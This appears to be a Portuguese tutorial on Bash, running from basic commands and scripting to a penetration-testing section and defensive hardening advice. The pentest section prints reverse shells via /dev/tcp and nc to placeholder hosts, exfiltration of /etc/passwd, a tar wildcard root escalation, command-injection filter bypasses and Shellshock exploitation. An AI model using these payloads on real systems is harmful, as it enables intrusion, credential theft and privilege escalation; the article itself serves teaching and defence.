---
title: "Bash: o que é, comandos, scripts e uso no pentest Linux"
description: "Bash do zero: o que é, comandos básicos, scripts com if, for e array. Depois reverse shell, erros que levam a root e como escrever scripts mais seguros."
image: /bash-linux-guida-completa.webp
draft: false
date: 2027-01-01
categories:
  - linux
subcategories:
  - filesystem
tags:
  - bash
  - shell
  - linux
  - terminale
  - sysadmin
slug: bash
keyword: bash
ai_label: translated
---
**Bash é o shell mais usado no Linux: o programa que lê os comandos digitados no terminal e os executa.** Aqui você começa pelos comandos básicos e chega a escrever scripts de verdade. Depois vem o lado ofensivo: reverse shell, scripts de root que se deixam explorar e filtros para contornar em laboratório. No final, como fechar essas portas.

## O que significa Bash

Bash é um programa que lê um comando, executa e mostra o resultado para você. O nome significa **Bourne-Again Shell**. Programas assim se chamam **shells**, e o Bash é o mais usado no Linux: você já o encontra instalado no Ubuntu, no Debian, no Kali e em quase todo lugar.

O Bash também é uma linguagem: os comandos que você digita à mão podem ir para um arquivo de texto, com condições e repetições, e rodar tudo de uma vez. Esse arquivo é um **script Bash**.

### Diferença entre terminal, shell e Bash

São três coisas diferentes que se abrem juntas, por isso se confundem:

![Do comando que você escreve ao sistema que o executa](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM3NyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7ZmxvdyZxdW90OywgWyZxdW90O1Rlcm1pbmFsIHwgQSBqYW5lbGEgb25kZSB2b2PDqiBlc2NyZXZlIGUgbMOqJnF1b3Q7LCAmcXVvdDtCYXNoIHwgTyBzaGVsbDogZW50ZW5kZSBvIGNvbWFuZG8gZSBvIGV4ZWN1dGEmcXVvdDssICZxdW90O0xpbnV4IHwgTyBzaXN0ZW1hIHF1ZSBleGVjdXRhIG8gcHJvZ3JhbWEmcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzc3IiBmaWxsPSIjNmIwMDAxIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjI0IiB3aWR0aD0iNTEyIiBoZWlnaHQ9IjgzIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSIyODAiIHk9IjYyIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4xLiBUZXJtaW5hbDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9Ijg4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj5BIGphbmVsYSBvbmRlIHZvY8OqIGVzY3JldmUgZSBsw6o8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjEwNyIgeDI9IjI4MCIgeTI9IjE0NSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iMjQiIHk9IjE0NyIgd2lkdGg9IjUxMiIgaGVpZ2h0PSI4MyIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIxODUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjQiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPjIuIEJhc2g8L3RleHQ+CiAgPHRleHQgeD0iMjgwIiB5PSIyMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTkiIGZvbnQtd2VpZ2h0PSI0MDAiIGZpbGw9IiNmZmZmZmYiPk8gc2hlbGw6IGVudGVuZGUgbyBjb21hbmRvIGUgbyBleGVjdXRhPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMzAiIHgyPSIyODAiIHkyPSIyNjgiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjI0IiB5PSIyNzAiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMzA4IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj4zLiBMaW51eDwvdGV4dD4KICA8dGV4dCB4PSIyODAiIHk9IjMzNCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOSIgZm9udC13ZWlnaHQ9IjQwMCIgZmlsbD0iI2ZmZmZmZiI+TyBzaXN0ZW1hIHF1ZSBleGVjdXRhIG8gcHJvZ3JhbWE8L3RleHQ+Cjwvc3ZnPgo=)

O terminal é a tela, o shell é quem escuta você, e o Bash é um dos shells possíveis. Para saber qual você está usando:

```bash
# O shell atribuído ao seu usuário
echo $SHELL

# A versão do Bash
bash --version
```

### Zsh vs Bash e sh: o que muda

| Shell | Onde você encontra | Quando importa |
| --- | --- | --- |
| Bash | Quase todas as distribuições Linux | A escolha normal para scripts |
| sh | Em todo lugar: no Ubuntu é um link para `dash` | Scripts essenciais e sistemas reduzidos |
| Zsh | macOS e Kali Linux | Confortável no uso interativo, com mais sugestões |

A diferença que realmente trava você é entre Bash e `sh`. Os arrays, os colchetes duplos `[[ ]]` e as conexões com `/dev/tcp` em `dash` não existem. Se um comando copiado de um guia falha sem motivo, muitas vezes quem o está lendo é `sh`: escreva `bash` e tente de novo.

Oh My Bash e Oh My Zsh não são outros shells. São coleções de temas e atalhos que você acrescenta ao que já tem.

### Git Bash e Bash no Windows

No Windows você tem dois caminhos, e eles servem para coisas diferentes.

- **Git Bash** vem com o Git for Windows. É uma emulação: você tem o Git e os comandos mais comuns, mas continua trabalhando no Windows. Serve para repositórios e pequenos scripts.
- **WSL** instala um Linux de verdade dentro do Windows, por padrão o Ubuntu. É a escolha certa para aprender Bash e para as ferramentas de segurança.

Para o WSL, abra o PowerShell como administrador, rode este comando e reinicie:

```powershell
wsl --install
```

### Git Bash: download e primeiros passos

Baixe o Git for Windows em `gitforwindows.org`, ou instale pelo PowerShell:

```powershell
winget install --id Git.Git -e --source winget
```

Depois abra o **Git Bash** pelo menu Iniciar, ou clicando com o botão direito em uma pasta. No começo, duas coisas confundem: os discos são escritos de outro jeito, então `C:\Users` vira `/c/Users`, e para colar usa-se Shift+Ins, não Ctrl+V.

```bash
cd /c/Users
ls -la
git --version
```

Num teste em uma máquina Windows, procure por esta instalação: ela traz consigo `bash`, `ssh` e `curl`, programas de verdade que a empresa já aprovou.

## Comandos Bash que você precisa conhecer primeiro

Com estes você se movimenta no sistema, lê arquivos e encontra o que precisa:

| Comando | O que faz |
| --- | --- |
| `pwd` | Mostra em que pasta você está |
| `ls -la` | Lista os arquivos, inclusive os ocultos, com as permissões |
| `cd /etc` | Entra em uma pasta |
| `cat file.txt` | Mostra um arquivo |
| `cp`, `mv`, `rm` | Copia, move, apaga |
| `grep testo file.txt` | Procura um texto dentro de um arquivo |
| `chmod +x script.sh` | Torna um arquivo executável |
| `man bash` | Abre o manual do Bash |

`rm` não tem lixeira: o que você apaga está perdido. Para a lista completa, existe a dos 100 comandos Linux mais usados.

### Pipe e redirecionamentos: unir comandos

O **pipe** (`|`) passa o resultado de um comando para o seguinte. O **redirecionamento** (`>`) manda o resultado para um arquivo. Três canais têm um número: 0 é o que entra, 1 é o resultado, 2 são os erros.

```bash
# Só as linhas que contêm bash
cat /etc/passwd | grep bash

# Salva o resultado (sobrescreve o arquivo)
ls > list.txt

# Acrescenta no fim, sem apagar
ls >> list.txt

# Resultado e erros no mesmo arquivo
ls /etc /missing > all.txt 2>&1

# Descarta os erros
find / -name "*.conf" 2>/dev/null
```

Para encadear: `&&` executa o segundo comando só se o primeiro der certo, `||` só se ele falhar, `;` em qualquer caso.

## Bash script: escreva o seu primeiro script

Para fazer um bash script, crie um arquivo `hello.sh` com este conteúdo:

```bash
#!/bin/bash
# Cumprimenta a pessoa indicada
name="$1"
echo "Hello $name"
```

A primeira linha se chama **shebang** e diz com qual programa ler o arquivo: `/bin/bash` é o caminho do Bash. As linhas que começam com `#` são comentários. `$1` é a primeira palavra que você escreve depois do nome do script. Deixe-o executável e rode:

```bash
chmod +x hello.sh
./hello.sh Marta
```

```text
Hello Marta
```

O `./` é necessário porque o Bash procura programas só nas pastas listadas na variável `PATH`, e a pasta onde você está normalmente não está lá.

### Variáveis, aspas e entrada

Uma variável se cria sem espaços em volta do igual e se lê com o cifrão. As aspas decidem como ela é tratada:

```bash
name="Hackita"

# Imprime: Hello Hackita
echo "Hello $name"

# Imprime: Hello $name
echo 'Hello $name'

# O resultado de um comando dentro de uma variável
today=$(date +%F)

# Pede um valor a quem usa o script
read -rp "Address: " ip
```

Acostume-se a sempre escrever `"$name"`, com aspas duplas. Sem elas, um nome com espaço vira dois nomes. No nosso teste, `ls` em `report finale.txt` procurou dois arquivos diferentes e não encontrou nenhum. Mais adiante você vai ver que o mesmo erro pode abrir uma porta para um atacante.

### Arrays no Bash

Um array é uma lista dentro de uma única variável. A contagem começa do zero:

```bash
hosts=(web01 web02 db01)

# O primeiro elemento: web01
echo "${hosts[0]}"

# Quantos são: 3
echo "${#hosts[@]}"

for host in "${hosts[@]}"; do
  echo "$host"
done
```

### Bash if: if, elif e else

No bash if, o espaço depois de `[[` e antes de `]]` é obrigatório. É a primeira coisa a conferir quando um `if` não funciona.

```bash
file="$1"

if [[ -f "$file" ]]; then
  echo "It is a file"
elif [[ -d "$file" ]]; then
  echo "It is a folder"
else
  echo "Not found"
fi
```

| Condição | Verdadeira quando |
| --- | --- |
| `-f` | O arquivo existe e é um arquivo comum |
| `-d` | Existe e é uma pasta |
| `-z` | O texto está vazio |
| `==` e `!=` | Os textos são iguais ou diferentes |
| `-eq`, `-gt`, `-lt` | Números: igual, maior, menor |

### For loop em Bash, while e until

O `for` repete para cada elemento, o `while` enquanto uma condição for verdadeira, `until` até ela se tornar verdadeira:

```bash
# Dez voltas
for i in {1..10}; do
  echo "$i"
done

# Cada arquivo de texto da pasta
for f in *.txt; do
  echo "$f"
done

# Um arquivo lido linha por linha
while IFS= read -r host; do
  echo "$host"
done < hosts.txt

# Até zero
n=3
until [[ $n -eq 0 ]]; do
  n=$((n-1))
done
```

Não escreva `for f in $(ls *.txt)`: um arquivo com espaço no nome é partido em dois. `*.txt` sozinho faz a coisa certa.

### Funções

Uma função dá um nome a um grupo de comandos. Dentro dela, `$1` é o primeiro valor que você passa, e `local` mantém a variável ali dentro:

```bash
greet() {
  local name="$1"
  echo "Hello $name"
}

greet Marta
```

### Parar nos erros: set, trap e exit code

Todo comando termina com um número, o **exit code**: 0 quer dizer sucesso, qualquer outro valor é problema. Você o lê com `echo $?`. Por padrão, o Bash continua mesmo depois de um erro. Estas linhas no começo do script o tornam mais cuidadoso:

```bash
#!/bin/bash
set -euo pipefail

tmp=$(mktemp)
trap 'rm -f "$tmp"' EXIT
```

- `-e` para no primeiro comando que falha, exceto em casos como os comandos dentro de um `if`.
- `-u` interrompe o script se você usar uma variável que não existe.
- `pipefail` percebe os erros no meio de um pipe: sem ele, `false | true` aparece como bem-sucedido.
- `trap ... EXIT` apaga o arquivo temporário aconteça o que acontecer.

Antes de usar um script, passe-o pelo **ShellCheck** com `shellcheck script.sh`: ele encontra sozinho as aspas que faltam. Para ver cada linha enquanto é executada, use `bash -x script.sh`.

## Bash no penetration test

Em um servidor Linux invadido, quase sempre existe Bash, e ele não dispara alarmes só por existir. Por isso é a primeira ferramenta de quem ataca: a MITRE o cataloga como a técnica T1059.004. Os comandos a seguir são para laboratórios, CTFs e testes autorizados por escrito.

### Reverse shell com Bash

Em um **reverse shell** é a máquina atacada que se conecta à sua. Costuma funcionar porque os firewalls controlam mais quem entra do que quem sai.

![Reverse shell: é a vítima que abre a conexão](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDMyMCIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtBdGFjYW50ZSB8IFNlcnZpZG9yIGF0aW5naWRvJnF1b3Q7LCAmcXVvdDshIDIgJmd0OyAxIHwgQWJyZSB1bWEgY29uZXjDo28gcGFyYSBvIGF0YWNhbnRlJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IEVudmlhIHVtIGNvbWFuZG8sIHBvciBleGVtcGxvIGlkJnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IERldm9sdmUgbyByZXN1bHRhZG8mcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iMzIwIiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjE0NiIgeTE9Ijc1IiB4Mj0iMTQ2IiB5Mj0iMzA4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPGxpbmUgeDE9IjQxNCIgeTE9Ijc1IiB4Mj0iNDE0IiB5Mj0iMzA4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMSIgc3Ryb2tlLWRhc2hhcnJheT0iNiw0Ii8+CiAgPHJlY3QgeD0iOTcuMzU2NCIgeT0iODkiIHdpZHRoPSIzNjUuMjg3IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTExIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj4xLiBBYnJlIHVtYSBjb25leMOjbyBwYXJhIG8gYXRhY2FudGU8L3RleHQ+CiAgPGxpbmUgeDE9IjQxNCIgeTE9IjEzOCIgeDI9IjE1MCIgeTI9IjEzOCIgc3Ryb2tlPSIjZmYwMTAzIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3dSZWQpIi8+CiAgPHJlY3QgeD0iOTYuNTg2IiB5PSIxNjIiIHdpZHRoPSIzNjYuODI4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBFbnZpYSB1bSBjb21hbmRvLCBwb3IgZXhlbXBsbyBpZDwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMjExIiB4Mj0iNDEwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxNjUuMzQ0IiB5PSIyMzUiIHdpZHRoPSIyMjkuMzEyIiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBEZXZvbHZlIG8gcmVzdWx0YWRvPC90ZXh0PgogIDxsaW5lIHgxPSI0MTQiIHkxPSIyODQiIHgyPSIxNTAiIHkyPSIyODQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iMTQ2IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5BdGFjYW50ZTwvdGV4dD4KICA8cmVjdCB4PSIyODgiIHk9IjI0IiB3aWR0aD0iMjUyIiBoZWlnaHQ9IjUxIiByeD0iOCIgZmlsbD0iIzAwMDAwMCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjIiLz4KICA8dGV4dCB4PSI0MTQiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlNlcnZpZG9yIGF0aW5naWRvPC90ZXh0Pgo8L3N2Zz4K)

Primeiro fique à escuta, depois execute a segunda linha no alvo:

```bash
# Na sua máquina
nc -lvnp <PORT>

# No alvo
bash -c 'bash -i >& /dev/tcp/<IP>/<PORT> 0>&1'
```

```text
Listening on 0.0.0.0 4444
Connection received on 127.0.0.1 38740
bash: no job control in this shell
prova@vm:~$ id
uid=30033(prova) gid=30033(prova) groups=30033(prova)
```

`/dev/tcp` não é um arquivo: é o Bash que, diante desse caminho, abre uma conexão. `>&` envia para lá resultados e erros, `0>&1` recebe dali os comandos. O `bash -c` externo é necessário porque o comando muitas vezes é lido por `sh`, que responde assim:

```text
sh: 1: cannot create /dev/tcp/127.0.0.1/8099: Directory nonexistent
```

Se não há Bash mas há `nc`, use um pipe com nome:

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> <PORT> >/tmp/f
```

Se nada chegar, tente uma porta que normalmente pode sair, como 443 ou 80.

### Estabilizar o shell (TTY)

O shell recém-obtido é incômodo: Ctrl+C o derruba, `su` às vezes se recusa a iniciar e as setas não funcionam. Ele não tem um **TTY**, ou seja, um terminal de verdade. Para dar um TTY a ele, faça assim:

1. No alvo: `python3 -c 'import pty; pty.spawn("/bin/bash")'`. Sem Python: `script /dev/null -qc /bin/bash`.
2. Aperte Ctrl+Z para pausar o shell e voltar para a sua máquina.
3. Na sua máquina: `stty raw -echo; fg`. Aperte Enter.
4. No alvo: `export TERM=xterm-256color`, depois `stty rows <ROWS> columns <COLUMNS>` com os números que `stty size` mostrar em outro terminal seu.

### Portas e arquivos sem instalar nada

No alvo, o [Nmap](/pt/artigos/nmap/) costuma faltar. O Bash já sabe testar uma porta e enviar um arquivo:

```bash
# Portas abertas em uma máquina interna
for p in 22 80 443 445 3306 8080; do
  timeout 1 bash -c "echo > /dev/tcp/<IP>/$p" 2>/dev/null && echo "$p open"
done

# Na sua máquina: recebe
nc -lvnp <PORT> > loot.txt

# No alvo: envia
cat /etc/passwd > /dev/tcp/<IP>/<PORT>
```

A transferência viaja em texto claro. Em um teste real, os dados do cliente só são copiados se o contrato previr, e criptografados.

### O que procurar assim que entrar

Três verificações rápidas, antes de rodar ferramentas barulhentas:

```bash
# Senhas escritas na linha de comando
grep -Ein "pass|-p|ssh |token|key" ~/.bash_history

# Script que você pode modificar
find / -type f -name "*.sh" -writable 2>/dev/null

# O que você pode executar como root
sudo -l
find / -perm -4000 -type f 2>/dev/null
```

O histórico costuma ser o caminho mais curto. No nosso exemplo de laboratório:

```text
2:mysql -u root -pEstate2024 clienti
3:ssh deploy@10.0.0.7
```

Uma senha e outro servidor para testar. Para uma busca completa, passe para a enumeração Linux ou para o LinPEAS.

### De um script com falhas ao root

Quando o root executa um script, seja a partir de `sudo` ou de um cron job, cada erro dentro desse script é uma possível escalada. Ao ler o script, procure estes seis casos. Nós testamos todos no Bash 5.2:

| O que você encontra | O que fazer com isso |
| --- | --- |
| `[[ $SECRET == $input ]]` sem aspas | Escreva `*` como senha e entre |
| `eval` com um valor seu | Acrescente `; id` e ele é executado |
| `[[ "$n" -eq 0 ]]` com um valor seu | `a[$(id >&2)]` executa `id` |
| Um comando sem caminho completo | Coloque o seu em uma pasta que vem antes no `PATH` |
| `tar czf backup.tgz *` em uma pasta onde você pode escrever | Crie arquivos com nomes que `tar` lê como opções |
| Um script que você pode modificar | Acrescente uma linha e espere |

O primeiro merece atenção, porque parece código correto:

```bash
#!/bin/bash
read -rsp "Password: " input; echo
if [[ $SECRET == $input ]]; then
  echo "access granted"
fi
```

Dentro de `[[ ]]`, o que fica à direita de `==` sem aspas é um padrão, e `*` quer dizer “qualquer coisa”. Com `*` entramos. Há coisa pior: `S*` passa e `A*` não, então testando uma letra de cada vez você descobre a senha inteira. O remédio são duas aspas: `"$input"`.

Para o curinga de `tar`, a partir da pasta onde o root vai fazer a cópia:

```bash
echo 'id > /tmp/proof.txt' > run.sh
echo > '--checkpoint=1'
echo > '--checkpoint-action=exec=bash run.sh'
```

O Bash substitui `*` pelos nomes dos arquivos, e `tar` toma dois desses nomes por opções. Se o script usar `./*`, o truque não funciona. Os outros caminhos estão no guia sobre escalada de privilégios no Linux.

### Bash com SUID e sudo

**SUID** é uma permissão que faz um programa rodar com os direitos do seu dono. Se `bash` a tem e pertence ao root, basta isto:

```bash
# Bash com SUID
bash -p

# Bash permitido pelo sudo
sudo bash
```

```text
uid=30033(prova) gid=30033(prova) euid=0(root) groups=30033(prova)
```

O que conta é `euid=0`: você age como root. Sem `-p`, o Bash abre mão desses direitos sozinho e você continua sendo o usuário de antes. É o erro típico de quem encontra o arquivo certo e acha que não funciona. Para os outros programas exploráveis há o GTFOBins.

### Contornar os filtros de uma command injection

Se um site passa o seu texto para um shell, mas bloqueia espaços ou certas palavras, o Bash aceita muitas formas do mesmo comando:

```bash
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w\ho\ami
echo <BASE64> | base64 -d | bash
```

`${IFS}` contém o espaço, as aspas e as barras somem antes da execução. Para quem defende, a lição é clara: uma lista de palavras proibidas não basta. O texto do usuário não pode chegar a um shell.

### Sair de um shell restrito (rbash)

`rbash` é o Bash com proibições: sem `cd`, sem `/` nos nomes dos comandos, sem redirecionamentos. Veja o que ainda resta com `compgen -c` e `echo $PATH`. Se entre os comandos permitidos houver outro shell, as proibições acabam ali:

```bash
bash

# Diretamente no acesso SSH
ssh user@<IP> -t "bash --noprofile"
```

Vale o mesmo para programas que abrem um shell dentro deles, como `vim` ou `less`.

### Shellshock (CVE-2014-6271)

Até a versão 4.3, o Bash executava os comandos escondidos no fim de uma variável de ambiente. Bastava uma página web CGI (antigo jeito de fazer um script responder a um site) para comandar o servidor. Hoje ele aparece em equipamentos nunca atualizados e em CTFs.

```bash
# Teste na máquina: se aparecer VULNERABLE, ela é vulnerável
env x='() { :;}; echo VULNERABLE' bash -c 'echo test'

# Verificação remota
nmap -sV -p 80 --script http-shellshock --script-args uri=/cgi-bin/status.sh <IP>

# Execução de um comando
curl -H 'User-Agent: () { :; }; echo; /usr/bin/id' http://<IP>/cgi-bin/status.sh
```

Em uma versão atual, o primeiro comando imprime apenas `test`.

## Defender-se: scripts seguros e controles

Quase todos os ataques acima partem de um script escrito com pressa. Para os que rodam como root:

- **Aspas em volta de cada variável**, inclusive à direita de `==`.
- **Nada de `eval`** com valores que vêm de fora.
- **Confira os números** antes de usá-los: `case "$n" in ""|*[!0-9]*) exit 1;; esac`.
- **Caminhos completos** para os comandos, ou `PATH=/usr/bin:/bin` nas primeiras linhas.
- **`./*` no lugar de `*`** quando você passa arquivos para um comando.
- **Permissões**: script e pasta devem ser do root e modificáveis só pelo root.
- **Senhas fora dos scripts** e da linha de comando, onde acabam no histórico e na lista de processos.

Procure também os arquivos SUID que você não reconhece: uma cópia de `bash` com essa permissão é uma porta deixada aberta. Depois olhe `~/.bashrc`: uma linha acrescentada ali volta a rodar a cada novo shell interativo, e é um jeito simples de continuar lá dentro.

### O que observar nos logs

O histórico do Bash não é prova. O usuário pode desligá-lo ou apagá-lo, e com `HISTCONTROL=ignorespace` basta um espaço antes do comando para não deixar rastro. É preciso algo que o usuário não controle, como `auditd`. Esta regra registra cada programa executado pelo usuário do servidor web (33 no Debian e no Ubuntu):

```bash
sudo auditctl -a always,exit -F arch=b64 -S execve -F uid=33 -k web
sudo ausearch -k web -i
```

- **Um shell iniciado pelo servidor web**: `www-data` que executa `bash` ou `sh` precisa ser explicado na hora.
- **Bash com uma conexão aberta para fora**: normalmente ele não abre nenhuma. É sinal de reverse shell.
- **`base64 -d` seguido de `bash`**: alguém está escondendo um comando.

Bloqueie também as conexões de saída de que o servidor não precisa. É a medida que barra mais reverse shells com menos trabalho.

### curl | bash: o que você está realmente executando

Muitos programas se instalam com uma linha que baixa um script e o passa direto para o Bash:

```bash
curl -fsSL <URL> | bash
```

É cômodo, mas você executa um código que não leu, com as suas permissões. Se o site for falso ou tiver sido invadido, o estrago é imediato. Os criminosos sabem disso e colocam em anúncios páginas que imitam as de programas famosos, com uma linha idêntica exceto pelo endereço. Três passos bastam para ficar mais tranquilo:

```bash
curl -fsSL <URL> -o install.sh
less install.sh
bash install.sh
```

Confira se o domínio é o oficial, digitado por você e não copiado de um anúncio, e não acrescente `sudo` se o guia não explicar por que ele é necessário. Quem defende pode procurar nos logs `curl` ou `wget` seguidos de um shell.

## Perguntas frequentes sobre Bash

### Bash é uma linguagem de programação?

É um shell com a linguagem Bash embutida: tem variáveis, condições, laços e funções. Serve muito bem para encadear outros programas. Para cálculos complexos ou dados estruturados, é melhor usar Python.

### Qual a diferença entre shell e Bash?

Shell é a categoria, Bash é um modelo. Zsh, Fish e `sh` também são shells.

### O que significa -f em um if do Bash?

Verifica se o caminho existe e é um arquivo comum. `if [ -f /etc/passwd ]` é verdadeiro, com `/etc` é falso porque é uma pasta: para ela se usa `-d`.

### Docker exec bash: como abrir o Bash em um container?

Com `docker exec -it <CONTAINER> bash`. Se ele responder que `bash` não existe, a imagem é reduzida: use `docker exec -it <CONTAINER> sh`.

### Como criar um bash alias?

Escreva `alias ll='ls -la'`. Ele vale até você fechar o terminal. Para mantê-lo, acrescente a mesma linha no fim de `~/.bashrc` e abra um terminal novo.

### Como volto ao Bash se uso o Zsh?

Para testar, escreva `bash`, e com `exit` você volta. Para trocar de shell de forma permanente, use `chsh -s /bin/bash`, depois saia e entre de novo.

## Fontes

- [bash(1) - página de manual do Linux](https://man7.org/linux/man-pages/man1/bash.1.html)
- [Install WSL - Microsoft Learn](https://learn.microsoft.com/en-us/windows/wsl/install)
- [Command and Scripting Interpreter: Unix Shell, T1059.004 - MITRE ATT&CK](https://attack.mitre.org/techniques/T1059/004/)
